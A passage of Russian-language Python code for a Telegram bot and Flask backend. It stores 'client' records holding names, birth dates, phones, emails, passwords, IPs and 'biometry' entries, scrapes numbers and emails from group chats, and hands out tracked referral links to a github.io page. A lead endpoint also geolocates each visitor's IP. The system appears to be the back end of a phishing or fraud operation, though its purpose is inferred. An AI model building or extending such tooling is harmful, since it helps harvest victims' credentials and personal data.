        bot.send_message(chat_id, "🗑 Собранные за сегодня номера и почты из каналов очищены.")
        return

    elif data.startswith("create_from_cap:"):
        cap_id = int(data.split(":")[1])
        cap = get_capture_by_id(cap_id)
        if not cap:
            bot.answer_callback_query(call.id, "Запись не найдена.", show_alert=True)
            return

        phones = cap.get("phones", [])
        emails = cap.get("emails", [])
        new_client = {
            "id": get_next_client_id(),
            "type": "manual",
            "fullName": "Не указано",
            "dob": "Не указана",
            "phone": phones[0] if phones else "Не указан",
            "email": emails[0] if emails else "Не указана",
            "password": "Не указан",
            "group": f"{cap.get('chat_title')} ({cap.get('chat_id')})",
            "manager": cap.get("sender_name", "Не назначен"),
            "specs": "Нет",
            "comment": f"Создано из сообщения в канале ({cap.get('time')})",
            "createdAt": datetime.now().strftime("%d.%m.%Y, %H:%M:%S")
        }
        clients_db.append(new_client)
        save_clients(clients_db)
        bot.answer_callback_query(call.id, f"Клиент #{new_client['id']} создан!")
        send_client_card(chat_id, new_client)
        return

    elif data.startswith("recent_cap:"):
        client_id = int(data.split(":")[1])
        client = get_client_by_id(client_id)
        if not client:
            bot.answer_callback_query(call.id, "Клиент не найден.", show_alert=True)
            return

        markup = build_recent_combined_inline(client_id)
        if not markup:
            bot.answer_callback_query(
                call.id,
                "За сегодня в канале ещё не скидывали номеров или почт.",
                show_alert=True
            )
            return

        bot.answer_callback_query(call.id)
        bot.send_message(
            chat_id,
            f"⚡ Выберите недавние данные из канала для подстановки клиенту #{client_id}:",
            reply_markup=markup
        )
        return

    elif data.startswith("use_ph:"):
        _, c_id_str, cap_id_str, idx_str = data.split(":")
        client_id, cap_id, idx = int(c_id_str), int(cap_id_str), int(idx_str)
        client = get_client_by_id(client_id)
        cap = get_capture_by_id(cap_id)
        if not client or not cap or idx >= len(cap.get("phones", [])):
            bot.answer_callback_query(call.id, "Данные не найдены.", show_alert=True)
            return

        chosen_phone = cap["phones"][idx]
        client["phone"] = chosen_phone
        if client.get("group") in (None, "", "Не привязана"):
            client["group"] = f"{cap.get('chat_title')} ({cap.get('chat_id')})"
        save_clients(clients_db)
        admin_states.pop(chat_id, None)
        bot.answer_callback_query(call.id, f"Телефон {chosen_phone} применён!")
        bot.send_message(
            chat_id,
            f"✅ Номер `{chosen_phone}` (от {cap.get('sender_name')}) привязан к клиенту #{client_id}.",
            parse_mode="Markdown",
            reply_markup=main_menu_keyboard(chat_id)
        )
        send_client_card(chat_id, client)
        return

    elif data.startswith("use_em:"):
        _, c_id_str, cap_id_str, idx_str = data.split(":")
        client_id, cap_id, idx = int(c_id_str), int(cap_id_str), int(idx_str)
        client = get_client_by_id(client_id)
        cap = get_capture_by_id(cap_id)
        if not client or not cap or idx >= len(cap.get("emails", [])):
            bot.answer_callback_query(call.id, "Данные не найдены.", show_alert=True)
            return

        chosen_email = cap["emails"][idx]
        client["email"] = chosen_email
        if client.get("group") in (None, "", "Не привязана"):
            client["group"] = f"{cap.get('chat_title')} ({cap.get('chat_id')})"
        save_clients(clients_db)
        admin_states.pop(chat_id, None)
        bot.answer_callback_query(call.id, f"Почта {chosen_email} применена!")
        bot.send_message(
            chat_id,
            f"✅ Эл. почта `{chosen_email}` (от {cap.get('sender_name')}) привязан к клиенту #{client_id}.",
            parse_mode="Markdown",
            reply_markup=main_menu_keyboard(chat_id)
        )
        send_client_card(chat_id, client)
        return

    elif data.startswith("use_both:"):
        _, c_id_str, cap_id_str = data.split(":")
        client_id, cap_id = int(c_id_str), int(cap_id_str)
        client = get_client_by_id(client_id)
        cap = get_capture_by_id(cap_id)
        if not client or not cap:
            bot.answer_callback_query(call.id, "Данные не найдены.", show_alert=True)
            return

        if cap.get("phones"):
            client["phone"] = cap["phones"][0]
        if cap.get("emails"):
            client["email"] = cap["emails"][0]
        if client.get("group") in (None, "", "Не привязана"):
            client["group"] = f"{cap.get('chat_title')} ({cap.get('chat_id')})"
        save_clients(clients_db)
        admin_states.pop(chat_id, None)
        bot.answer_callback_query(call.id, "Номер и почта применены!")
        bot.send_message(
            chat_id,
            f"✅ Данные от {cap.get('sender_name')} применены к клиенту #{client_id}.",
            reply_markup=main_menu_keyboard(chat_id)
        )
        send_client_card(chat_id, client)
        return

    elif data.startswith("draft_ph:"):
        _, cap_id_str, idx_str = data.split(":")
        cap = get_capture_by_id(int(cap_id_str))
        state = admin_states.get(chat_id)
        if not state or state.get("action") != "create_step_phone" or not cap:
            bot.answer_callback_query(call.id, "Шаг уже завершён.")
            return
        idx = int(idx_str)
        chosen_phone = cap["phones"][idx]
        state["draft"]["phone"] = chosen_phone
        state["draft"]["group"] = f"{cap.get('chat_title')} ({cap.get('chat_id')})"
        state["action"] = "create_step_email"
        bot.answer_callback_query(call.id, f"Выбран номер {chosen_phone}")
        prompt_step_email(chat_id)
        return

    elif data.startswith("draft_em:"):
        _, cap_id_str, idx_str = data.split(":")
        cap = get_capture_by_id(int(cap_id_str))
        state = admin_states.get(chat_id)
        if not state or state.get("action") != "create_step_email" or not cap:
            bot.answer_callback_query(call.id, "Шаг already завершён.")
            return
        idx = int(idx_str)
        chosen_email = cap["emails"][idx]
        state["draft"]["email"] = chosen_email
        if not state["draft"].get("group"):
            state["draft"]["group"] = f"{cap.get('chat_title')} ({cap.get('chat_id')})"
        state["action"] = "create_step_password"
        bot.answer_callback_query(call.id, f"Выбрана почта {chosen_email}")
        bot.send_message(
            chat_id,
            "🔑 Шаг 4/5: Введите пароль клиента (или нажмите «⏭ Пропустить»):",
            reply_markup=cancel_keyboard(with_skip=True)
        )
        return

    if data == "admin_add_manager":
        admin_states[chat_id] = {"action": "admin_add_manager"}
        bot.answer_callback_query(call.id)
        bot.send_message(
            chat_id,
            "👨‍💼 Введите Telegram ID менеджера и (по желанию) его имя через пробел, либо впишите данные менеджера вручную.\n\n"
            "Примеры:\n"
            "`123456789 Иван`\n"
            "`987654321`\n"
            "`@manager_alex (Алексей)`",
            parse_mode="Markdown",
            reply_markup=cancel_keyboard()
        )
        return

    elif data == "admin_list_managers":
        bot.answer_callback_query(call.id)
        managers = admin_config.get("managers", [])
        if not managers:
            bot.send_message(chat_id, "📭 Список менеджеров пуст.")
            return

        text_lines = ["👨‍💼 Зарегистрированные менеджеры:\n"]
        markup = InlineKeyboardMarkup(row_width=1)
        for idx, m in enumerate(managers):
            m_id = m.get("id", "Н/Д")
            m_name = m.get("name", "Без имени")
            m_date = m.get("addedAt", "")
            text_lines.append(f"{idx + 1}. {m_name} (ID: {m_id}) — {m_date}")
            markup.add(InlineKeyboardButton(f"🗑 Удалить: {m_name} ({m_id})", callback_data=f"del_manager:{idx}"))

        bot.send_message(chat_id, "\n".join(text_lines), reply_markup=markup)
        return

    elif data.startswith("del_manager:"):
        idx = int(data.split(":")[1])
        managers = admin_config.get("managers", [])
        if 0 <= idx < len(managers):
            removed = managers.pop(idx)
            save_admin_config(admin_config)
            bot.answer_callback_query(call.id, f"Менеджер {removed.get('name')} удален.")
            bot.send_message(chat_id, f"🗑 Менеджер {removed.get('name')} ({removed.get('id')}) удален из списка.")
        else:
            bot.answer_callback_query(call.id, "Менеджер не найден.")
        return

    elif data == "admin_set_reg_channel":
        admin_states[chat_id] = {"action": "admin_set_reg_channel"}
        bot.answer_callback_query(call.id)
        bot.send_message(
            chat_id,
            "📢 Введите ID канала/группы (например, `-1001234567890` или `@channel_name`), куда бот будет отправлять уведомления о регистрации менеджеров, карточки и отчёты:\n\n"
            "*(Бот должен быть участником/администратором этого канала или группы)*",
            parse_mode="Markdown",
            reply_markup=cancel_keyboard()
        )
        return

    elif data == "admin_add_group":
        admin_states[chat_id] = {"action": "admin_add_group"}
        bot.answer_callback_query(call.id)
        bot.send_message(
            chat_id,
            "🔗 Введите название или ID | Название группы/канала для ассоциации с клиентами.\n\n"
            "Примеры:\n"
            "`-100123456789 Основной канал`\n"
            "`VIP Группа №1`",
            parse_mode="Markdown",
            reply_markup=cancel_keyboard()
        )
        return

    elif data == "admin_list_groups":
        bot.answer_callback_query(call.id)
        groups = admin_config.get("groups", [])
        if not groups:
            bot.send_message(chat_id, "📭 Список групп и каналов пуст.")
            return

        text_lines = ["🗂 Группы и каналы для ассоциации:\n"]
        markup = InlineKeyboardMarkup(row_width=1)
        for idx, g in enumerate(groups):
            g_id = g.get("id", "")
            g_title = g.get("title", "Без названия")
            text_lines.append(f"{idx + 1}. {g_title} ({g_id})")
            markup.add(InlineKeyboardButton(f"🗑 Удалить: {g_title}", callback_data=f"del_group:{idx}"))

        bot.send_message(chat_id, "\n".join(text_lines), reply_markup=markup)
        return

    elif data.startswith("del_group:"):
        idx = int(data.split(":")[1])
        groups = admin_config.get("groups", [])
        if 0 <= idx < len(groups):
            removed = groups.pop(idx)
            save_admin_config(admin_config)
            bot.answer_callback_query(call.id, f"Группа {removed.get('title')} удалена.")
            bot.send_message(chat_id, f"🗑 Группа/канал «{removed.get('title')}» удалена.")
        else:
            bot.answer_callback_query(call.id, "Запись не найдена.")
        return

    elif data == "admin_add_account":
        admin_states[chat_id] = {"action": "admin_add_account"}
        bot.answer_callback_query(call.id)
        bot.send_message(
            chat_id,
            "🔑 Введите почту (или логин) и пароль через пробел для добавления нового аккаунта входа в бота:\n\n"
            "Пример:\n`manager@mail.ru mySecretPass123`",
            parse_mode="Markdown",
            reply_markup=cancel_keyboard()
        )
        return

    if data.startswith("view_client:"):
        client_id = int(data.split(":")[1])
        client = get_client_by_id(client_id)
        if not client:
            bot.answer_callback_query(call.id, "Запись не найдена.", show_alert=True)
            return
        bot.answer_callback_query(call.id)
        send_client_card(chat_id, client)

    elif data.startswith("send_to_channel:"):
        client_id = int(data.split(":")[1])
        client = get_client_by_id(client_id)
        if not client:
            bot.answer_callback_query(call.id, "Запись не найдена.", show_alert=True)
            return

        target_channel = admin_config.get("reg_channel")
        if not target_channel:
            bot.answer_callback_query(
                call.id,
                "Канал не привязан! Укажите канал в меню «👑 Админ».",
                show_alert=True
            )
            return

        try:
            send_client_card(target_channel, client, with_markup=False)
            bot.answer_callback_query(call.id, "✅ Карточка отправлена в канал!")
        except Exception as e:
            bot.answer_callback_query(call.id, f"Ошибка отправки: {e}", show_alert=True)

    elif data.startswith("set_mgr:"):
        _, client_id_str, mgr_idx_str = data.split(":")
        client_id = int(client_id_str)
        mgr_idx = int(mgr_idx_str)
        client = get_client_by_id(client_id)
        managers = admin_config.get("managers", [])

        if client and 0 <= mgr_idx < len(managers):
            m = managers[mgr_idx]
            client["manager"] = f"{m.get('name')} (ID: {m.get('id')})"
            save_clients(clients_db)
            admin_states.pop(chat_id, None)
            bot.answer_callback_query(call.id, "Менеджер назначен!")
            bot.send_message(chat_id, f"✅ Менеджер для клиента #{client_id} назначен.", reply_markup=main_menu_keyboard(chat_id))
            send_client_card(chat_id, client)
        else:
            bot.answer_callback_query(call.id, "Ошибка выбора менеджера.")

    elif data.startswith("set_grp:"):
        _, client_id_str, grp_idx_str = data.split(":")
        client_id = int(client_id_str)
        grp_idx = int(grp_idx_str)
        client = get_client_by_id(client_id)
        groups = admin_config.get("groups", [])

        if client and 0 <= grp_idx < len(groups):
            g = groups[grp_idx]
            client["group"] = f"{g.get('title')} ({g.get('id')})"
            save_clients(clients_db)
            admin_states.pop(chat_id, None)
            bot.answer_callback_query(call.id, "Группа/канал привязана!")
            bot.send_message(chat_id, f"✅ Группа/канал для клиента #{client_id} обновлена.", reply_markup=main_menu_keyboard(chat_id))
            send_client_card(chat_id, client)
        else:
            bot.answer_callback_query(call.id, "Ошибка выбора группы.")

    elif any(data.startswith(prefix) for prefix in (
        "edit_name:", "edit_dob:", "edit_phone:", "edit_email:", "edit_password:",
        "edit_group:", "edit_manager:", "edit_specs:", "edit_comment:"
    )):
        action, client_id_str = data.split(":")
        client_id = int(client_id_str)
        client = get_client_by_id(client_id)
        if not client:
            bot.answer_callback_query(call.id, "Запись не найдена.", show_alert=True)
            return

        admin_states[chat_id] = {"action": action, "client_id": client_id}
        bot.answer_callback_query(call.id)

        if action == "edit_phone":
            recent_ph_markup = build_recent_phones_inline(client_id)
            if recent_ph_markup:
                bot.send_message(
                    chat_id,
                    f"📥 Выберите недавний номер из канала для клиента #{client_id}:",
                    reply_markup=recent_ph_markup
                )
            bot.send_message(
                chat_id,
                f"📞 Или введите номер телефона вручную для клиента #{client_id}:",
                reply_markup=cancel_keyboard()
            )
            return

        if action == "edit_email":
            recent_em_markup = build_recent_emails_inline(client_id)
            if recent_em_markup:
                bot.send_message(
                    chat_id,
                    f"📥 Выберите недавнюю эл. почту из канала для клиента #{client_id}:",
                    reply_markup=recent_em_markup
                )
            bot.send_message(
                chat_id,
                f"📧 Или введите эл. почту вручную для клиента #{client_id}:",
                reply_markup=cancel_keyboard()
            )
            return

        if action == "edit_manager":
            managers = admin_config.get("managers", [])
            if managers:
                markup = InlineKeyboardMarkup(row_width=1)
                for idx, m in enumerate(managers):
                    markup.add(InlineKeyboardButton(
                        f"👨‍💼 {m.get('name')} (ID: {m.get('id')})",
                        callback_data=f"set_mgr:{client_id}:{idx}"
                    ))
                bot.send_message(
                    chat_id,
                    f"👨‍💼 Выберите менеджера из списка для клиента #{client_id}:",
                    reply_markup=markup
                )
            bot.send_message(
                chat_id,
                f"✍️ Или введите ID / Имя менеджера вручную для клиента #{client_id}:",
                reply_markup=cancel_keyboard()
            )
            return

        if action == "edit_group":
            groups = admin_config.get("groups", [])
            if groups:
                markup = InlineKeyboardMarkup(row_width=1)
                for idx, g in enumerate(groups):
                    markup.add(InlineKeyboardButton(
                        f"📢 {g.get('title')} ({g.get('id')})",
                        callback_data=f"set_grp:{client_id}:{idx}"
                    ))
                bot.send_message(
                    chat_id,
                    f"📢 Выберите группу или канал из списка для клиента #{client_id}:",
                    reply_markup=markup
                )
            bot.send_message(
                chat_id,
                f"✍️ Или введите название / ID группы или канала вручную для клиента #{client_id}:",
                reply_markup=cancel_keyboard()
            )
            return

        prompts = {
            "edit_name": f"✏️ Введите новое ФИО для клиента #{client_id}:",
            "edit_dob": f"📅 Введите новую дату рождения (ДР) для клиента #{client_id}:",
            "edit_password": f"🔑 Введите пароль для клиента #{client_id}:",
            "edit_specs": f"⚙️ Введите дополнительные характеристики для клиента #{client_id}:",
            "edit_comment": f"💬 Введите комментарий для клиента #{client_id}:",
        }
        bot.send_message(chat_id, prompts[action], reply_markup=cancel_keyboard())


def prompt_step_phone(chat_id):
    cleanup_captures()
    markup = InlineKeyboardMarkup(row_width=1)
    added = 0
    for cap in reversed(channel_captures):
        cap_id = cap.get("id")
        sender = cap.get("sender_name", "")
        for idx, ph in enumerate(cap.get("phones", [])):
            markup.add(InlineKeyboardButton(
                f"📞 {ph} — от {sender} ({cap.get('time')})",
                callback_data=f"draft_ph:{cap_id}:{idx}"
            ))
            added += 1
            if added >= 8:
                break
        if added >= 8:
            break

    if added > 0:
        bot.send_message(
            chat_id,
            "📥 Вы можете выбрать недавний номер из канала одним нажатием:",
            reply_markup=markup
        )
    bot.send_message(
        chat_id,
        "📞 Шаг 2/5: Введите номер телефона клиента вручную (или нажмите «⏭ Пропустить»):",
        reply_markup=cancel_keyboard(with_skip=True)
    )


def prompt_step_email(chat_id):
    cleanup_captures()
    markup = InlineKeyboardMarkup(row_width=1)
    added = 0
    for cap in reversed(channel_captures):
        cap_id = cap.get("id")
        sender = cap.get("sender_name", "")
        for idx, em in enumerate(cap.get("emails", [])):
            markup.add(InlineKeyboardButton(
                f"📧 {em} — от {sender} ({cap.get('time')})",
                callback_data=f"draft_em:{cap_id}:{idx}"
            ))
            added += 1
            if added >= 8:
                break
        if added >= 8:
            break

    if added > 0:
        bot.send_message(
            chat_id,
            "📥 Вы можете выбрать недавнюю эл. почту из канала одним нажатием:",
            reply_markup=markup
        )
    bot.send_message(
        chat_id,
        "📧 Шаг 3/5: Введите эл. почту клиента вручную (или нажмите «⏭ Пропустить»):",
        reply_markup=cancel_keyboard(with_skip=True)
    )


@bot.message_handler(content_types=['photo', 'video', 'document'])
def handle_group_media(message):
    if message.chat.type in ('group', 'supergroup'):
        process_channel_or_group_message(message)


@bot.message_handler(content_types=['text'])
def handle_text(message):
    if message.chat.type in ('group', 'supergroup'):
        process_channel_or_group_message(message)
        return

    chat_id = message.chat.id
    text = message.text.strip()

    if not is_authorized(chat_id):
        bot.reply_to(message, "🔒 Сначала выполните вход: `/login логин пароль`", parse_mode="Markdown")
        return

    if text == "❌ Отмена":
        admin_states.pop(chat_id, None)
        bot.send_message(chat_id, "Действие отменено.", reply_markup=main_menu_keyboard(chat_id))
        return

    if text in ("🔗 Ссылка", "Ссылка"):
        admin_states.pop(chat_id, None)
        
        ref_code = str(uuid.uuid4())[:8] 
        
        user = message.from_user
        manager_info = {
            "id": user.id,
            "username": user.username or "без_юзернейма",
            "name": f"{user.first_name} {user.last_name or ''}".strip()
        }
        
        referrals_db[ref_code] = manager_info
        save_referrals(referrals_db)
        
        bot.send_message(
            chat_id,
            f"🔗 *Ваша уникальная реферальная ссылка:*\n\n"
            f"` https://longtermbowl.github.io/bzdr6nbrdyx5/?ref={ref_code}`\n\n"
            f"🔑 *Код:* `{ref_code}`\n"
            f"Теперь при переходе по этой ссылке визиты будут закрепляться за вами.",
            parse_mode="Markdown",
            reply_markup=main_menu_keyboard(chat_id)
        )
        return

    if text == "📢 Рассылка":
        if chat_id in admin_config.get("superadmins", []):
            admin_states.pop(chat_id, None)
            admin_states[chat_id] = {"action": "broadcast_managers"}
            bot.send_message(
                chat_id,
                "📢 Введите сообщение, которое будет отправлено всем авторизованным менеджерам и пользователям панели:\n\nДля отмены нажмите «❌ Отмена».",
                reply_markup=cancel_keyboard()
            )
        return

    if text in ("📋 Недавние", "📋 Недавние запросы", "1 🚀", "1"):
        admin_states.pop(chat_id, None)
        show_recent_requests(chat_id)
        return

    if text in ("🔍 Клиенты", "🔍 Поиск по имени", "2"):
        admin_states.pop(chat_id, None)
        bot.send_message(
            chat_id,
            "🔍 Управление клиентами (поиск и добавление):",
            reply_markup=button_clients_inline_menu()
        )
        return

    if text in ("📊 Отчёт", "📊 Отчёт за день", "3"):
        admin_states.pop(chat_id, None)
        show_daily_report_panel(chat_id)
        return

    if text in ("👑 Админ", "👑 Администратор", "4"):
        admin_states.pop(chat_id, None)
        bot.send_message(
            chat_id,
            format_admin_summary(),
            reply_markup=admin_panel_inline_keyboard()
        )
        return

    if text == "📥 Недавние из канала":
        admin_states.pop(chat_id, None)
        show_recent_captures(chat_id)
        return

    if text == "➕ Новый клиент":
        admin_states[chat_id] = {"action": "create_step_name", "draft": {}}
        bot.send_message(
            chat_id,
            "👤 Шаг 1/5: Введите ФИО нового клиента:",
            reply_markup=cancel_keyboard()
        )
        return

    state = admin_states.get(chat_id)
    if state:
        action = state.get("action")
        
        if action == "broadcast_managers":
            admin_states.pop(chat_id, None)
            
            sent = 0
            for m_id in authorized_chats:
                if m_id == chat_id: 
                    continue
                try:
                    bot.send_message(m_id, f"🔔 <b>Сообщение от Администратора:</b>\n\n{text}", parse_mode="HTML")
                    sent += 1
                except Exception as e:
                    pass
                    
            bot.send_message(
                chat_id, 
                f"✅ Сообщение успешно разослано {sent} пользователям.", 
                reply_markup=main_menu_keyboard(chat_id)
            )
            return

        if action == "visit_set_name":
            state["client_name"] = text
            state["action"] = "visit_set_dob"
            bot.send_message(chat_id, "📅 Шаг 2/4: Введите дату рождения (ДР) клиента (или нажмите «⏭ Пропустить»):", reply_markup=cancel_keyboard(with_skip=True))
            return
            
        elif action == "visit_set_dob":
            state["client_dob"] = text if text != "⏭ Пропустить" else "Не указана"
            state["action"] = "visit_set_phone"
            bot.send_message(chat_id, "📞 Шаг 3/4: Введите номер телефона клиента:", reply_markup=cancel_keyboard())
            return
            
        elif action == "visit_set_phone":
            state["client_phone"] = text
            state["action"] = "visit_set_email"
            bot.send_message(chat_id, "📧 Шаг 4/4: Введите email клиента (можно несколько через запятую):", reply_markup=cancel_keyboard())
            return
            
        elif action == "visit_set_email":
            emails = [e.strip() for e in text.split(',') if e.strip()]
            visit_id = state.get("visit_id")
            
            if visit_id in visits_db:
                visit = visits_db[visit_id]
                visit["client_name"] = state.get("client_name")
                visit["client_dob"] = state.get("client_dob", "Не указана")
                visit["client_phone"] = state.get("client_phone")
                visit["client_emails"] = emails
                
                new_text = visit.get("original_text", "") + (
                    f"\n\n✅ <b>Данные клиента привязаны к визиту:</b>\n"
                    f"👤 <b>ФИО:</b> {visit['client_name']}\n"
                    f"📅 <b>Дата рождения:</b> {visit['client_dob']}\n"
                    f"📞 <b>Телефон:</b> {visit['client_phone']}\n"
                    f"📧 <b>Email:</b> {', '.join(emails)}"
                )
                visit["original_text"] = new_text
                save_visits(visits_db)
                
                markup = InlineKeyboardMarkup(row_width=1)
                markup.add(
                    InlineKeyboardButton("✍️ Изменить данные", callback_data=f"visit_add:{visit_id}")
                )
                markup.add(InlineKeyboardButton("🚫 Заблокировать", callback_data=f"visit_block:{visit_id}"))
                
                for m in visit.get("messages", []):
                    try:
                        bot.edit_message_text(
                            chat_id=m["chat_id"],
                            message_id=m["message_id"],
                            text=new_text,
                            parse_mode="HTML",
                            reply_markup=markup
                        )
                    except telebot.apihelper.ApiTelegramException as e:
                        if "there is no text in the message to edit" in str(e).lower() or "message to edit not found" not in str(e).lower():
                            try:
                                bot.edit_message_caption(
                                    chat_id=m["chat_id"],
                                    message_id=m["message_id"],
                                    caption=new_text,
                                    parse_mode="HTML",
                                    reply_markup=markup
                                )
                            except Exception as inner_e:
                                print(f"Ошибка при обновлении caption о визите: {inner_e}")
                    except Exception as e:
                        print(f"Ошибка при обновлении сообщения о визите: {e}")
                
            admin_states.pop(chat_id, None)
            bot.send_message(
                chat_id, 
                "✅ Карточка визита успешно обновлена! Поднимитесь к исходному сообщению.",
                reply_markup=main_menu_keyboard(chat_id)
            )
            return

        elif action == "create_step_name":
            state["draft"]["fullName"] = text
            state["action"] = "create_step_phone"
            prompt_step_phone(chat_id)
            return

        elif action == "create_step_phone":
            state["draft"]["phone"] = "Не указан" if text == "⏭ Пропустить" else text
            state["action"] = "create_step_email"
            prompt_step_email(chat_id)
            return

        elif action == "create_step_email":
            state["draft"]["email"] = "Не указана" if text == "⏭ Пропустить" else text
            state["action"] = "create_step_password"
            bot.send_message(
                chat_id,
                "🔑 Шаг 4/5: Введите пароль клиента (или нажмите «⏭ Пропустить»):",
                reply_markup=cancel_keyboard(with_skip=True)
            )
            return

        elif action == "create_step_password":
            state["draft"]["password"] = "Не указан" if text == "⏭ Пропустить" else text
            state["action"] = "create_step_group"
            bot.send_message(
                chat_id,
                "📢 Шаг 5/5: Введите группу или канал ассоциации (или нажмите «⏭ Пропустить»):",
                reply_markup=cancel_keyboard(with_skip=True)
            )
            return

        elif action == "create_step_group":
            draft = state.get("draft", {})
            if text == "⏭ Пропустить":
                group_val = draft.get("group", "Не привязана")
            else:
                group_val = text
            admin_states.pop(chat_id, None)

            new_client = {
                "id": get_next_client_id(),
                "type": "manual",
                "fullName": draft.get("fullName", "Не указано"),
                "dob": "Не указана",
                "phone": draft.get("phone", "Не указан"),
                "email": draft.get("email", "Не указана"),
                "password": draft.get("password", "Не указан"),
                "group": group_val,
                "manager": "Не назначен",
                "specs": "Нет",
                "comment": "Нет",
                "createdAt": datetime.now().strftime("%d.%m.%Y, %H:%M:%S")
            }
            clients_db.append(new_client)
            save_clients(clients_db)
            bot.send_message(
                chat_id,
                f"✅ Клиент #{new_client['id']} успешно создан!",
                reply_markup=main_menu_keyboard(chat_id)
            )
            send_client_card(chat_id, new_client)
            return

        elif action == "admin_add_manager":
            admin_states.pop(chat_id, None)
            parts = text.split(maxsplit=1)
            raw_id = parts[0].strip()
            mgr_name = parts[1].strip() if len(parts) > 1 else raw_id

            now_str = datetime.now().strftime("%d.%m.%Y, %H:%M:%S")
            manager_entry = {
                "id": raw_id,
                "name": mgr_name,
                "addedAt": now_str
            }
            admin_config["managers"].append(manager_entry)
            save_admin_config(admin_config)

            if raw_id.lstrip("-").isdigit():
                authorized_chats.add(int(raw_id))
                save_authorized_chats(authorized_chats)

            reg_channel = admin_config.get("reg_channel")
            channel_status = ""
            if reg_channel:
                reg_msg = (
                    "✅ Зарегистрирован новый менеджер!\n\n"
                    f"👨‍💼 Имя / Тег: {mgr_name}\n"
                    f"🆔 Telegram ID: {raw_id}\n"
                    f"🕒 Дата регистрации: {now_str}"
                )
                try:
                    bot.send_message(reg_channel, reg_msg)
                    channel_status = f"\n📢 Запись опубликована в канале ({reg_channel})."
                except Exception as e:
                    channel_status = f"\n⚠️ Не удалось отправить в канал ({reg_channel}): {e}"

            bot.send_message(
                chat_id,
                f"✅ Менеджер «{mgr_name}» (ID: {raw_id}) успешно зарегистрирован!{channel_status}",
                reply_markup=main_menu_keyboard(chat_id)
            )
            return

        elif action == "admin_set_reg_channel":
            admin_states.pop(chat_id, None)
            admin_config["reg_channel"] = text
            save_admin_config(admin_config)
            bot.send_message(
                chat_id,
                f"✅ Канал/группа для регистрации и отчётов установлена: {text}",
                reply_markup=main_menu_keyboard(chat_id)
            )
            return

        elif action == "admin_add_group":
            admin_states.pop(chat_id, None)
            parts = text.split(maxsplit=1)
            if len(parts) == 2 and (parts[0].startswith("-") or parts[0].startswith("@") or parts[0].isdigit()):
                g_id, g_title = parts[0], parts[1]
            else:
                g_id, g_title = text, text

            admin_config["groups"].append({"id": g_id, "title": g_title})
            save_admin_config(admin_config)
            bot.send_message(
                chat_id,
                f"✅ Группа/канал «{g_title}» добавлена в список ассоциаций.",
                reply_markup=main_menu_keyboard(chat_id)
            )
            return

        elif action == "admin_add_account":
            admin_states.pop(chat_id, None)
            parts = text.split(maxsplit=1)
            if len(parts) != 2:
                bot.send_message(
                    chat_id,
                    "❌ Ошибка: введите почту/логин и пароль через пробел.",
                    reply_markup=main_menu_keyboard(chat_id)
                )
                return
            login_val, pass_val = parts[0].strip(), parts[1].strip()
            admin_config["accounts"][login_val] = pass_val
            save_admin_config(admin_config)
            bot.send_message(
                chat_id,
                f"✅ Аккаунт `{login_val}` успешно добавлен для входа через `/login`.",
                parse_mode="Markdown",
                reply_markup=main_menu_keyboard(chat_id)
            )
            return

        elif action == "search_name":
            admin_states.pop(chat_id, None)
            query = text.lower()
            results = []
            for c in clients_db:
                searchable = " ".join([
                    str(c.get("fullName", "")),
                    str(c.get("dob", "")),
                    str(c.get("phone", "")),
                    str(c.get("email", "")),
                    str(c.get("password", "")),
                    str(c.get("group", "")),
                    str(c.get("manager", "")),
                    str(c.get("ip", "")),
                    str(c.get("specs", "")),
                    str(c.get("comment", "")),
                ]).lower()
                if query in searchable:
                    results.append(c)

            if not results:
                bot.send_message(
                    chat_id,
                    f"❌ По запросу «{text}» ничего не найдено.",
                    reply_markup=main_menu_keyboard(chat_id)
                )
                return

            markup = InlineKeyboardMarkup(row_width=1)
            for c in results[-15:][::-1]:
                icon = "📸" if c.get("type") == "biometry" else ("🔔" if c.get("type") == "lead" else "🗂")
                name_disp = c.get("fullName") or c.get("ip") or "Без имени"
                phone_disp = c.get("phone") or ""
                extra_info = f" | {phone_disp}" if phone_disp and phone_disp != "Не указан" else ""
                markup.add(InlineKeyboardButton(
                    f"{icon} #{c['id']} | {name_disp}{extra_info}",
                    callback_data=f"view_client:{c['id']}"
                ))

            bot.send_message(
                chat_id,
                f"✅ Найдено записей: {len(results)}. Выберите клиента:",
                reply_markup=markup
            )
            bot.send_message(chat_id, "Возврат в главное меню.", reply_markup=main_menu_keyboard(chat_id))
            return

        elif action in (
            "edit_name", "edit_dob", "edit_phone", "edit_email", "edit_password",
            "edit_group", "edit_manager", "edit_specs", "edit_comment"
        ):
            client_id = state.get("client_id")
            admin_states.pop(chat_id, None)
            client = get_client_by_id(client_id)
            if not client:
                bot.send_message(chat_id, "❌ Клиент не найден.", reply_markup=main_menu_keyboard(chat_id))
                return

            field_map = {
                "edit_name": ("fullName", "ФИО"),
                "edit_dob": ("dob", "Дата рождения"),
                "edit_phone": ("phone", "Номер телефона"),
                "edit_email": ("email", "Эл. почта"),
                "edit_password": ("password", "Пароль"),
                "edit_group": ("group", "Группа / Канал"),
                "edit_manager": ("manager", "Менеджер"),
                "edit_specs": ("specs", "Доп. характеристики"),
                "edit_comment": ("comment", "Комментарий"),
            }
            field_key, field_label = field_map[action]
            client[field_key] = text

            if action == "edit_manager":
                reg_channel = admin_config.get("reg_channel")
                if reg_channel:
                    try:
                        bot.send_message(
                            reg_channel,
                            f"👨‍💼 Назначен менеджер для клиента #{client_id} ({client.get('fullName', 'Без имени')}):\n"
                            f"🆔 Менеджер: {text}"
                        )
                    except Exception:
                        pass

            save_clients(clients_db)
            bot.send_message(
                chat_id,
                f"✅ Поле «{field_label}» для клиента #{client_id} успешно обновлено.",
                reply_markup=main_menu_keyboard(chat_id)
            )
            send_client_card(chat_id, client)
            return

    bot.send_message(
        chat_id,
        "Выберите раздел на нижней панели (`📋 Недавние`, `🔍 Клиенты`, `📊 Отчёт`, `👑 Админ`, `🔗 Ссылка`, `📢 Рассылка`) или откройте «Меню»:",
        parse_mode="Markdown",
        reply_markup=main_menu_keyboard(chat_id)
    )


app = Flask(__name__)
CORS(app)


@app.route('/')
@app.route('/health')
def health_check():
    return "OK", 200


@app.route('/api/lead', methods=['POST'])
def receive_lead():
    data = request.json or {}

    required_fields = ['fullName', 'address', 'phone', 'email']
    for field in required_fields:
        if not data.get(field) or str(data.get(field)).strip() == '':
            return jsonify({'status': 'error', 'message': f'Поле {field} обязательное'}), 400

    ip_address = request.headers.get('CF-Connecting-IP')
    if not ip_address:
        ip_address = request.headers.get('X-Real-IP')
    if not ip_address:
        ip_address = request.headers.get('X-Forwarded-For', request.remote_addr)
    if ip_address and ',' in ip_address:
        ip_address = ip_address.split(',')[0].strip()

    location, isp = get_geo_info(ip_address)
